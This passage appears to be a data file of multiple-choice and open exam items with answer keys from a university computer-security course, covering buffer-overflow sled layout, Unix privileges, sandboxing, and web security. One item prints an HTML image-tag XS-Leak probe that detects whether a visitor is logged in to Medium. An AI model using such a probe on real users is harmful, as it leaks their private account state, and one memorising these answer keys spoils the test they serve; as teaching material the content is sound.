            'Correta. B cobre retornos entre 100 e 200 com buffer+300 e conduz o sled até shellcode em 396. C salta para um sled que acaba por atravessar bytes de endereços, cujo efeito não é garantido. A não escreve o retorno no intervalo indicado; D não põe um retorno útil. Assume-se stack executável e ausência de NUL impeditivo.',
        },
        {
          text: 'Place the shellcode at str[496], write 0x90 to all 4-byte positions from 0 to 96 and from 204 to 492, and write &buffer to all 4-byte positions from 100 to 200.',
          correct: false,
          explanation:
            'Incorreta. B cobre retornos entre 100 e 200 com buffer+300 e conduz o sled até shellcode em 396. C salta para um sled que acaba por atravessar bytes de endereços, cujo efeito não é garantido. A não escreve o retorno no intervalo indicado; D não põe um retorno útil. Assume-se stack executável e ausência de NUL impeditivo.',
        },
        {
          text: 'Place the shellcode at str[396], write 0x90 to all 4-byte positions from 0 to 492.',
          correct: false,
          explanation:
            'Incorreta. B cobre retornos entre 100 e 200 com buffer+300 e conduz o sled até shellcode em 396. C salta para um sled que acaba por atravessar bytes de endereços, cujo efeito não é garantido. A não escreve o retorno no intervalo indicado; D não põe um retorno útil. Assume-se stack executável e ausência de NUL impeditivo.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q14',
    title: 'Comunicação entre processos (14)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'sistemas',
    prompt:
      'In a modern Unix Operating System, a process owned by a non-root user:',
    solution:
      '**A.** Can only communicate with other processes of different users via system calls.',
    reasoning:
      'Comunicação entre utilizadores diferentes usa mecanismos mediados pelo kernel. EUID pode diferir de RUID; não há exceção para escrever no primeiro megabyte do kernel.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Can only communicate with other processes of different users via system calls.',
          correct: true,
          explanation:
            'Correta. Comunicação entre utilizadores diferentes usa mecanismos mediados pelo kernel. EUID pode diferir de RUID; não há exceção para escrever no primeiro megabyte do kernel.',
        },
        {
          text: 'Always has the permissions of the owner.',
          correct: false,
          explanation:
            'Incorreta. Comunicação entre utilizadores diferentes usa mecanismos mediados pelo kernel. EUID pode diferir de RUID; não há exceção para escrever no primeiro megabyte do kernel.',
        },
        {
          text: 'Cannot write to kernel memory, except for the first megabyte.',
          correct: false,
          explanation:
            'Incorreta. Comunicação entre utilizadores diferentes usa mecanismos mediados pelo kernel. EUID pode diferir de RUID; não há exceção para escrever no primeiro megabyte do kernel.',
        },
        {
          text: 'Cannot write to the memory of other processes of the same user.',
          correct: false,
          explanation:
            'Incorreta. Comunicação entre utilizadores diferentes usa mecanismos mediados pelo kernel. EUID pode diferir de RUID; não há exceção para escrever no primeiro megabyte do kernel.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q15',
    title: 'Interposição (15)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'sistemas',
    prompt:
      'System Call Interposition (SCI) is an important concepts in system’s design. Which is not a valid example of SCI?',
    solution: '**D.** Google NaCl sandboxes.',
    reasoning:
      'ptrace, seccomp e LSM mediam operações na fronteira do sistema. NaCl valida e restringe instruções e endereços, como isolamento por software.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'The ptrace system call.',
          correct: false,
          explanation:
            'Incorreta. ptrace, seccomp e LSM mediam operações na fronteira do sistema. NaCl valida e restringe instruções e endereços, como isolamento por software.',
        },
        {
          text: 'seccomp (Secure Computing Mode).',
          correct: false,
          explanation:
            'Incorreta. ptrace, seccomp e LSM mediam operações na fronteira do sistema. NaCl valida e restringe instruções e endereços, como isolamento por software.',
        },
        {
          text: 'LSM (Linux Security Modules).',
          correct: false,
          explanation:
            'Incorreta. ptrace, seccomp e LSM mediam operações na fronteira do sistema. NaCl valida e restringe instruções e endereços, como isolamento por software.',
        },
        {
          text: 'Google NaCl sandboxes.',
          correct: true,
          explanation:
            'Correta. ptrace, seccomp e LSM mediam operações na fronteira do sistema. NaCl valida e restringe instruções e endereços, como isolamento por software.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q16',
    title: 'Hipervisores (16)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'sistemas',
    prompt: 'In system virtualization, which is true?',
    solution: '**C.** All the other options are false.',
    reasoning:
      'Virtualização aninhada permite hipervisores sobre hipervisores. Nenhum tipo garante ausência de side channels ou virtualização indetetável; as outras três são falsas.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'A Type-2 hypervisor cannot rely on a Type-1 hypervisor.',
          correct: false,
          explanation:
            'Incorreta. Virtualização aninhada permite hipervisores sobre hipervisores. Nenhum tipo garante ausência de side channels ou virtualização indetetável; as outras três são falsas.',
        },
        {
          text: 'A Type-1 hypervisor is vulnerable to sidechannels while a Type-2 hypervisor is not.',
          correct: false,
          explanation:
            'Incorreta. Virtualização aninhada permite hipervisores sobre hipervisores. Nenhum tipo garante ausência de side channels ou virtualização indetetável; as outras três são falsas.',
        },
        {
          text: 'All the other options are false.',
          correct: true,
          explanation:
            'Correta. Virtualização aninhada permite hipervisores sobre hipervisores. Nenhum tipo garante ausência de side channels ou virtualização indetetável; as outras três são falsas.',
        },
        {
          text: 'A Type-2 hypervisor makes it harder for a OS to detect that it is being virtualized than a Type-1 hypervisor.',
          correct: false,
          explanation:
            'Incorreta. Virtualização aninhada permite hipervisores sobre hipervisores. Nenhum tipo garante ausência de side channels ou virtualização indetetável; as outras três são falsas.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q17',
    title: 'execve não invoca shell (17)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'sistemas',
    prompt:
      'Remember the Environment Variable and Set-UID Program Lab. We have experimented with environment variables and processes. Which of the following sentences is true?\n\n- **A.** The execve function calls a shell function with a programmer-supplied environment.\n- **B.** The system function calls a shell function with the environment loaded from ∼/.bashrc.\n- **C.** The system function forks a process before calling a shell function with an empty environment.\n- **D.** The execve function calls a shell function with the environment of the calling process.\n\nCompare the alternatives and justify your answer.',
    solution:
      'A chave marca A, mas execve substitui a imagem pelo executável indicado com argv e envp fornecidos. Só invoca shell se esse for o executável escolhido. system usa ambiente herdado, não necessariamente ~/.bashrc nem ambiente vazio. Nenhuma alternativa é verdadeira como regra geral.',
    reasoning:
      'A chave marca A, mas execve substitui a imagem pelo executável indicado com argv e envp fornecidos. Só invoca shell se esse for o executável escolhido. system usa ambiente herdado, não necessariamente ~/.bashrc nem ambiente vazio. Nenhuma alternativa é verdadeira como regra geral.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'self',
      checklist: [
        'A chave marca A, mas execve substitui a imagem pelo executável indicado com argv e envp fornecidos. Só invoca shell se esse for o executável escolhido. system usa ambiente herdado, não necessariamente ~/.bashrc nem ambiente vazio. Nenhuma alternativa é verdadeira como regra geral.',
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q18',
    title: 'SFI (18)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'sistemas',
    prompt: 'A form of Software Fault Isolation (SFI) consists in:',
    solution:
      '**A.** Segmenting the memory region available to each web page in a browser.',
    reasoning:
      'SFI restringe por software endereços e operações a uma região permitida. Segmentar logicamente a memória usada por uma página exemplifica essa técnica.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Segmenting the memory region available to each web page in a browser.',
          correct: true,
          explanation:
            'Correta. SFI restringe por software endereços e operações a uma região permitida. Segmentar logicamente a memória usada por uma página exemplifica essa técnica.',
        },
        {
          text: 'Installing user-space hooks on system calls inside the kernel.',
          correct: false,
          explanation:
            'Incorreta. SFI restringe por software endereços e operações a uma região permitida. Segmentar logicamente a memória usada por uma página exemplifica essa técnica.',
        },
        {
          text: 'Monitoring the system calls performed by other processes.',
          correct: false,
          explanation:
            'Incorreta. SFI restringe por software endereços e operações a uma região permitida. Segmentar logicamente a memória usada por uma página exemplifica essa técnica.',
        },
        {
          text: 'Limiting root capabilities for docker containers.',
          correct: false,
          explanation:
            'Incorreta. SFI restringe por software endereços e operações a uma região permitida. Segmentar logicamente a memória usada por uma página exemplifica essa técnica.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q19',
    title: 'Fail-safe defaults (19)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'sistemas',
    prompt:
      'This comic can be seen as a parody on which fundamental systems security principle?\n\nComic transcribed: panel 1 says “Email account setup. To verify your identity, we need to ask you a question nobody else could answer.” Panel 2 shows “Q: Where are the bodies buried?” and the beginning of an answer, “Behind the”. In panel 3 the user changes this to “Behind the ... NICE TRY.” A nearby investigator says “Damn.”',
    solution: '**D.** Fail-safe defaults.',
    reasoning:
      'A operação recusa divulgar o segredo ao detetar acesso não autorizado. A chave interpreta a recusa como fail-safe defaults.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Economy of mechanism.',
          correct: false,
          explanation:
            'Incorreta. A operação recusa divulgar o segredo ao detetar acesso não autorizado. A chave interpreta a recusa como fail-safe defaults.',
        },
        {
          text: 'Separation of privilege.',
          correct: false,
          explanation:
            'Incorreta. A operação recusa divulgar o segredo ao detetar acesso não autorizado. A chave interpreta a recusa como fail-safe defaults.',
        },
        {
          text: 'Security through obscurity.',
          correct: false,
          explanation:
            'Incorreta. A operação recusa divulgar o segredo ao detetar acesso não autorizado. A chave interpreta a recusa como fail-safe defaults.',
        },
        {
          text: 'Fail-safe defaults.',
          correct: true,
          explanation:
            'Correta. A operação recusa divulgar o segredo ao detetar acesso não autorizado. A chave interpreta a recusa como fail-safe defaults.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q20',
    title: 'ABAC (20)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'sistemas',
    prompt: 'In the case of Attribute-Based Access Control, which is true?',
    solution:
      '**D.** Attributes are independently assigned to actors or to resources, and access is granted based on the attributes.',
    reasoning:
      'Atributos associam-se a atores, recursos e contexto. A política deriva direitos destes valores; atributo não é apenas outro nome para permissão.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Actor permissions, called attributes, are stored locally on each resource.',
          correct: false,
          explanation:
            'Incorreta. Atributos associam-se a atores, recursos e contexto. A política deriva direitos destes valores; atributo não é apenas outro nome para permissão.',
        },
        {
          text: 'A central authorization engine defines the permissions of actors on resources, called attributes.',
          correct: false,
          explanation:
            'Incorreta. Atributos associam-se a atores, recursos e contexto. A política deriva direitos destes valores; atributo não é apenas outro nome para permissão.',
        },
        {
          text: 'Access to resources, called attributes, is stored locally on each actor.',
          correct: false,
          explanation:
            'Incorreta. Atributos associam-se a atores, recursos e contexto. A política deriva direitos destes valores; atributo não é apenas outro nome para permissão.',
        },
        {
          text: 'Attributes are independently assigned to actors or to resources, and access is granted based on the attributes.',
          correct: true,
          explanation:
            'Correta. Atributos associam-se a atores, recursos e contexto. A política deriva direitos destes valores; atributo não é apenas outro nome para permissão.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q21',
    title: 'Autoridade retida (21)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'sistemas',
    prompt:
      'Is it possible for a root-owned program to retain root privileges after a setuid(u) system call that drops privileges to another user u?',
    solution:
      '**C.** Yes, it is possible because previously root-acquired capabilities are not revoked.',
    reasoning:
      'Capabilities no sentido geral incluem um descritor aberto com root, que pode continuar válido após setuid. Isso não recupera EUID 0. Linux capabilities são um mecanismo específico e podem ser limpas na transição.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'No, it is not possible because user u cannot invoke seteuid(root).',
          correct: false,
          explanation:
            'Incorreta. Capabilities no sentido geral incluem um descritor aberto com root, que pode continuar válido após setuid. Isso não recupera EUID 0. Linux capabilities são um mecanismo específico e podem ser limpas na transição.',
        },
        {
          text: 'Yes, it is possible because user u may invoke seteuid(root).',
          correct: false,
          explanation:
            'Incorreta. Capabilities no sentido geral incluem um descritor aberto com root, que pode continuar válido após setuid. Isso não recupera EUID 0. Linux capabilities são um mecanismo específico e podem ser limpas na transição.',
        },
        {
          text: 'Yes, it is possible because previously root-acquired capabilities are not revoked.',
          correct: true,
          explanation:
            'Correta. Capabilities no sentido geral incluem um descritor aberto com root, que pode continuar válido após setuid. Isso não recupera EUID 0. Linux capabilities são um mecanismo específico e podem ser limpas na transição.',
        },
        {
          text: 'No, it is not possible because all previously acquired capabilities are automatically revoked.',
          correct: false,
          explanation:
            'Incorreta. Capabilities no sentido geral incluem um descritor aberto com root, que pode continuar válido após setuid. Isso não recupera EUID 0. Linux capabilities são um mecanismo específico e podem ser limpas na transição.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q22',
    title: 'GET e observação (22)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'web',
    prompt: 'In the web security model, GET requests:',
    solution:
      '**B.** Can often be used to extract information, as they are typically allowed by the SOP.',
    reasoning:
      'GET cross-origin de imagens pode revelar eventos e tempos, mesmo sem ler a resposta. Cookies não estão ausentes de todos os GET.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Are more secure than POST requests because the site’s cookie is never sent.',
          correct: false,
          explanation:
            'Incorreta. GET cross-origin de imagens pode revelar eventos e tempos, mesmo sem ler a resposta. Cookies não estão ausentes de todos os GET.',
        },
        {
          text: 'Can often be used to extract information, as they are typically allowed by the SOP.',
          correct: true,
          explanation:
            'Correta. GET cross-origin de imagens pode revelar eventos e tempos, mesmo sem ler a resposta. Cookies não estão ausentes de todos os GET.',
        },
        {
          text: 'Are insecure because they are always sent through HTTP.',
          correct: false,
          explanation:
            'Incorreta. GET cross-origin de imagens pode revelar eventos e tempos, mesmo sem ler a resposta. Cookies não estão ausentes de todos os GET.',
        },
        {
          text: 'Are secure because an attacker cannot inject a malicious payload in the message body.',
          correct: false,
          explanation:
            'Incorreta. GET cross-origin de imagens pode revelar eventos e tempos, mesmo sem ler a resposta. Cookies não estão ausentes de todos os GET.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q23',
    title: 'Fetch Metadata (23)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'web',
    prompt:
      'There are various HTTP headers used for web security. Who defines Sec-Fetch-* headers?',
    solution: '**D.** Always the browser when sending requests.',
    reasoning:
      'O navegador define Sec-Fetch-* ao enviar o pedido. O servidor aplica a sua política com base nesse contexto.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Always the server when answering requests.',
          correct: false,
          explanation:
            'Incorreta. O navegador define Sec-Fetch-* ao enviar o pedido. O servidor aplica a sua política com base nesse contexto.',
        },
        {
          text: 'Depending on Sec-Fetch-Mode, the browser for cors requests and the server for non-cors requests.',
          correct: false,
          explanation:
            'Incorreta. O navegador define Sec-Fetch-* ao enviar o pedido. O servidor aplica a sua política com base nesse contexto.',
        },
        {
          text: 'The browser defines Sec-Fetch-Site, the server defines Sec-Fetch-Mode and the user defines Sec-Fetch-User.',
          correct: false,
          explanation:
            'Incorreta. O navegador define Sec-Fetch-* ao enviar o pedido. O servidor aplica a sua política com base nesse contexto.',
        },
        {
          text: 'Always the browser when sending requests.',
          correct: true,
          explanation:
            'Correta. O navegador define Sec-Fetch-* ao enviar o pedido. O servidor aplica a sua política com base nesse contexto.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q24',
    title: 'DOM XSS (24)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'web',
    prompt:
      'Does the client always need to communicate with the web server for a successful XSS attack?\n\n- **A.** No, because in a DOM XSS attack the browser automatically interprets the request’s parameters.\n- **B.** Yes, because the browser will store the request, but only execute eventual malicious payloads when it processes the response.\n- **C.** Yes, because the malicious JavaScript needs to be provided by the server.\n- **D.** No, because the browser may interpret JavaScript code injected in parameters before sending the request.\n\nCompare the alternatives and justify your answer.',
    solution:
      'A chave marca B, mas uma página já carregada pode ler um fragmento URL e passá-lo a um sink inseguro sem novo pedido. D exprime essa possibilidade. A é imprecisa: é preciso código vulnerável, não interpretação automática de todos os parâmetros.',
    reasoning:
      'A chave marca B, mas uma página já carregada pode ler um fragmento URL e passá-lo a um sink inseguro sem novo pedido. D exprime essa possibilidade. A é imprecisa: é preciso código vulnerável, não interpretação automática de todos os parâmetros.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'self',
      checklist: [
        'A chave marca B, mas uma página já carregada pode ler um fragmento URL e passá-lo a um sink inseguro sem novo pedido. D exprime essa possibilidade. A é imprecisa: é preciso código vulnerável, não interpretação automática de todos os parâmetros.',
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q25',
    title: 'ORM (25)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'web',
    prompt:
      'ORM (Object Relational Mapping) libraries are often used to connect an application with its database. Which is true?',
    solution:
      '**A.** ORM typically relies on parameterized queries to prevent SQL injection attacks.',
    reasoning:
      'ORMs usam normalmente queries parametrizadas, mas uma query raw concatenada pode continuar vulnerável. CSP não parametriza SQL.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'ORM typically relies on parameterized queries to prevent SQL injection attacks.',
          correct: true,
          explanation:
            'Correta. ORMs usam normalmente queries parametrizadas, mas uma query raw concatenada pode continuar vulnerável. CSP não parametriza SQL.',
        },
        {
          text: 'ORM ensures by design that there can be no SQL injection vulnerabilities.',
          correct: false,
          explanation:
            'Incorreta. ORMs usam normalmente queries parametrizadas, mas uma query raw concatenada pode continuar vulnerável. CSP não parametriza SQL.',
        },
        {
          text: 'ORM ensures that any SQL injection vulnerability can only be exploited via blind attacks.',
          correct: false,
          explanation:
            'Incorreta. ORMs usam normalmente queries parametrizadas, mas uma query raw concatenada pode continuar vulnerável. CSP não parametriza SQL.',
        },
        {
          text: 'ORM typically relies on Content Security Policy (CSP) to prevent injecting system calls in SQL queries.',
          correct: false,
          explanation:
            'Incorreta. ORMs usam normalmente queries parametrizadas, mas uma query raw concatenada pode continuar vulnerável. CSP não parametriza SQL.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q26',
    title: 'SOP e AJAX (26)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'web',
    prompt:
      'According to the default Same Origin Policy (SOP), the web browser shall:\n\n- **A.** Always disallow inline JavaScript scripts.\n- **B.** Never download inline JavaScript scripts.\n- **C.** Accept HTTP GET cross-origin requests arising from HTML but reject AJAX POST cross-origin requests coming from JavaScript.\n- **D.** Reject HTTP POST cross-origin requests arising from HTML and accept AJAX GET cross-origin requests coming from JavaScript.\n\nCompare the alternatives and justify your answer.',
    solution:
      'A chave C usa o modelo simplificado da prova. Um fetch POST simples pode ser enviado sem preflight; o que permanece bloqueado sem CORS é a leitura. POST HTML também pode ser enviado cross-origin.',
    reasoning:
      'A chave C usa o modelo simplificado da prova. Um fetch POST simples pode ser enviado sem preflight; o que permanece bloqueado sem CORS é a leitura. POST HTML também pode ser enviado cross-origin.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'self',
      checklist: [
        'A chave C usa o modelo simplificado da prova. Um fetch POST simples pode ser enviado sem preflight; o que permanece bloqueado sem CORS é a leitura. POST HTML também pode ser enviado cross-origin.',
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q27',
    title: 'SRI (27)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'web',
    prompt:
      'Subresource Integrity (SRI) is a web protection that ensures that downloaded scripts:',
    solution: '**B.** Match a hash stored in the site’s code.',
    reasoning:
      'O hash esperado fica no atributo integrity do HTML do site. Comparam-se os bytes descarregados com esse valor, sem exigir assinatura digital.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Are digitally signed by other trusted sites.',
          correct: false,
          explanation:
            'Incorreta. O hash esperado fica no atributo integrity do HTML do site. Comparam-se os bytes descarregados com esse valor, sem exigir assinatura digital.',
        },
        {
          text: 'Match a hash stored in the site’s code.',
          correct: true,
          explanation:
            'Correta. O hash esperado fica no atributo integrity do HTML do site. Comparam-se os bytes descarregados com esse valor, sem exigir assinatura digital.',
        },
        {
          text: 'Match a hash given by the script’s provider.',
          correct: false,
          explanation:
            'Incorreta. O hash esperado fica no atributo integrity do HTML do site. Comparam-se os bytes descarregados com esse valor, sem exigir assinatura digital.',
        },
        {
          text: 'Are digitally signed by the same site.',
          correct: false,
          explanation:
            'Incorreta. O hash esperado fica no atributo integrity do HTML do site. Comparam-se os bytes descarregados com esse valor, sem exigir assinatura digital.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q28',
    title: 'XS-Leaks e defesas (28)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'web',
    prompt:
      'A malicious webpage contains the following code. If a user is logged in, the url will redirect to the Medium logo image, otherwise to the Medium login page which is not an image and trigger an error. Which countermeasure could never be used to mitigate this attack? \n\n```html\n<img src="https://medium.com/m/login-redirect?redirectUrl=https%3A%2F%2Fmedium.com%2Ffavicon.ico"\n  onerror="alert(\'Not logged in\')" onload="alert(\'logged in\')">\n```\n\n- **A.** The Medium server defining SameSite=Strict cookies.\n- **B.** The browser setting the request’s Referrer and Origin headers.\n- **C.** The Medium server defining CSRF tokens on the login page.\n- **D.** The browser defining Sec-Fetch-Site=same-origin in the request.\n\nCompare the alternatives and justify your answer.',
    solution:
      'A chave C: um token só no login não altera o endpoint observado pela imagem. D é mal formulada: um navegador correto não marca um pedido cross-site como same-origin. SameSite e políticas de contexto podem bloquear a fuga.',
    reasoning:
      'A chave C: um token só no login não altera o endpoint observado pela imagem. D é mal formulada: um navegador correto não marca um pedido cross-site como same-origin. SameSite e políticas de contexto podem bloquear a fuga.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'self',
      checklist: [
        'A chave C: um token só no login não altera o endpoint observado pela imagem. D é mal formulada: um navegador correto não marca um pedido cross-site como same-origin. SameSite e políticas de contexto podem bloquear a fuga.',
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q1-1',
    title: 'Objetivos de malware (1.1)',
    source: 'Teste 1, 15/11/2023',
    topic: 'conceitos',
    prompt:
      'Which is not a common motivation for malware to compromise a user machine?',
    solution: '**D.** To perform a typo-squatting attack.',
    reasoning:
      'Typosquatting explora nomes ou domínios parecidos com os legítimos para atrair vítimas. Não exige comprometer previamente a máquina da vítima, ao contrário dos outros objetivos de malware apresentados.',
    explanation:
      '/cadeiras/fsi/principios-seguranca/#ativo-ameaça-e-vulnerabilidade',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'To use the machine for a cyber theft ring.',
          correct: false,
          explanation:
            'Incorreta. Typosquatting explora nomes ou domínios parecidos com os legítimos para atrair vítimas. Não exige comprometer previamente a máquina da vítima, ao contrário dos outros objetivos de malware apresentados.',
        },
        {
          text: 'To demand a ransom on the data.',
          correct: false,
          explanation:
            'Incorreta. Typosquatting explora nomes ou domínios parecidos com os legítimos para atrair vítimas. Não exige comprometer previamente a máquina da vítima, ao contrário dos outros objetivos de malware apresentados.',
        },
        {
          text: 'To steal user credentials.',
          correct: false,
          explanation:
            'Incorreta. Typosquatting explora nomes ou domínios parecidos com os legítimos para atrair vítimas. Não exige comprometer previamente a máquina da vítima, ao contrário dos outros objetivos de malware apresentados.',
        },
        {
          text: 'To perform a typo-squatting attack.',
          correct: true,
          explanation:
            'Correta. Typosquatting explora nomes ou domínios parecidos com os legítimos para atrair vítimas. Não exige comprometer previamente a máquina da vítima, ao contrário dos outros objetivos de malware apresentados.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q1-2',
    title: 'Adversarial thinking (1.2)',
    source: 'Teste 1, 15/11/2023',
    topic: 'conceitos',
    prompt:
      'Which of these statements is more precise? Adversarial thinking is about:',
    solution:
      '**B.** Questioning the security assumptions and understanding how to break a system.',
    reasoning:
      'Pensar como atacante implica questionar hipóteses e procurar comportamentos que violem objetivos. Desenvolvimento seguro e gestão de risco são atividades relacionadas, mas distintas.',
    explanation:
      '/cadeiras/fsi/principios-seguranca/#ativo-ameaça-e-vulnerabilidade',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Defining security from the perspective of the various attackers.',
          correct: false,
          explanation:
            'Incorreta. Pensar como atacante implica questionar hipóteses e procurar comportamentos que violem objetivos. Desenvolvimento seguro e gestão de risco são atividades relacionadas, mas distintas.',
        },
        {
          text: 'Questioning the security assumptions and understanding how to break a system.',
          correct: true,
          explanation:
            'Correta. Pensar como atacante implica questionar hipóteses e procurar comportamentos que violem objetivos. Desenvolvimento seguro e gestão de risco são atividades relacionadas, mas distintas.',
        },
        {
          text: 'Integrating secure development practices into the way you build software.',
          correct: false,
          explanation:
            'Incorreta. Pensar como atacante implica questionar hipóteses e procurar comportamentos que violem objetivos. Desenvolvimento seguro e gestão de risco são atividades relacionadas, mas distintas.',
        },
        {
          text: 'Analysing and balancing the risk / cost of possible attacks.',
          correct: false,
          explanation:
            'Incorreta. Pensar como atacante implica questionar hipóteses e procurar comportamentos que violem objetivos. Desenvolvimento seguro e gestão de risco são atividades relacionadas, mas distintas.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q1-3',
    title: 'Tríade CIA (1.3)',
    source: 'Teste 1, 15/11/2023',
    topic: 'conceitos',
    prompt:
      'Security is often described in terms of three broad axes, them being:',
    solution: '**C.** Confidentiality / Integrity / Availability',
    reasoning:
      'Confidentiality limita divulgação, Integrity limita alterações indevidas e Availability mantém o acesso legítimo.',
    explanation:
      '/cadeiras/fsi/principios-seguranca/#ativo-ameaça-e-vulnerabilidade',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Security / Exposure / Usability',
          correct: false,
          explanation:
            'Incorreta. Confidentiality limita divulgação, Integrity limita alterações indevidas e Availability mantém o acesso legítimo.',
        },
        {
          text: 'Confidentiality / Integrity / Authentication',
          correct: false,
          explanation:
            'Incorreta. Confidentiality limita divulgação, Integrity limita alterações indevidas e Availability mantém o acesso legítimo.',
        },
        {
          text: 'Confidentiality / Integrity / Availability',
          correct: true,
          explanation:
            'Correta. Confidentiality limita divulgação, Integrity limita alterações indevidas e Availability mantém o acesso legítimo.',
        },
        {
          text: 'Confidentiality / Functionality / Usability',
          correct: false,
          explanation:
            'Incorreta. Confidentiality limita divulgação, Integrity limita alterações indevidas e Availability mantém o acesso legítimo.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q1-4',
    title: 'Definir zero-day (1.4)',
    source: 'Teste 1, 15/11/2023',
    topic: 'conceitos',
    prompt:
      'Which of the following properties defines a zero-day vulnerability?',
    solution: '**B.** Its exploit was never publicly known before.',
    reasoning:
      'B é a formulação aceite na prova: a exploração ainda não era publicamente conhecida. O conceito técnico centra-se na falha desconhecida ou sem correção disponível. Um atacante pode conhecê-la, logo não significa que ninguém a conhece.',
    explanation:
      '/cadeiras/fsi/principios-seguranca/#ativo-ameaça-e-vulnerabilidade',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Some users do not know it exists.',
          correct: false,
          explanation:
            'Incorreta. B é a formulação aceite na prova: a exploração ainda não era publicamente conhecida. O conceito técnico centra-se na falha desconhecida ou sem correção disponível. Um atacante pode conhecê-la, logo não significa que ninguém a conhece.',
        },
        {
          text: 'Its exploit was never publicly known before.',
          correct: true,
          explanation:
            'Correta. B é a formulação aceite na prova: a exploração ainda não era publicamente conhecida. O conceito técnico centra-se na falha desconhecida ou sem correção disponível. Um atacante pode conhecê-la, logo não significa que ninguém a conhece.',
        },
        {
          text: 'It was mitigated zero days after being found.',
          correct: false,
          explanation:
            'Incorreta. B é a formulação aceite na prova: a exploração ainda não era publicamente conhecida. O conceito técnico centra-se na falha desconhecida ou sem correção disponível. Um atacante pode conhecê-la, logo não significa que ninguém a conhece.',
        },
        {
          text: 'No one in the world knows it exists.',
          correct: false,
          explanation:
            'Incorreta. B é a formulação aceite na prova: a exploração ainda não era publicamente conhecida. O conceito técnico centra-se na falha desconhecida ou sem correção disponível. Um atacante pode conhecê-la, logo não significa que ninguém a conhece.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q2-1',
    title: 'Comparar contramedidas (2.1)',
    source: 'Teste 1, 15/11/2023',
    topic: 'software',
    prompt:
      'There are various countermeasures to avoid attackers from usurping control of an application. Which of these statements is not true?\n\n- **A.** Memory tagging checks in hardware that pointers to allocated memory regions do not overflow.\n- **B.** Position-independent executables ensure that the relative positions of generated code can be randomised on each execution.\n- **C.** A shadow stack keeps copies of control structures and checks at program run-time that the original stack has not been compromised.\n- **D.** Control-flow integrity enforces that direct calls to system calls in the program follow a pre-determined control-flow graph.\n\nCompare the alternatives and justify your answer.',
    solution:
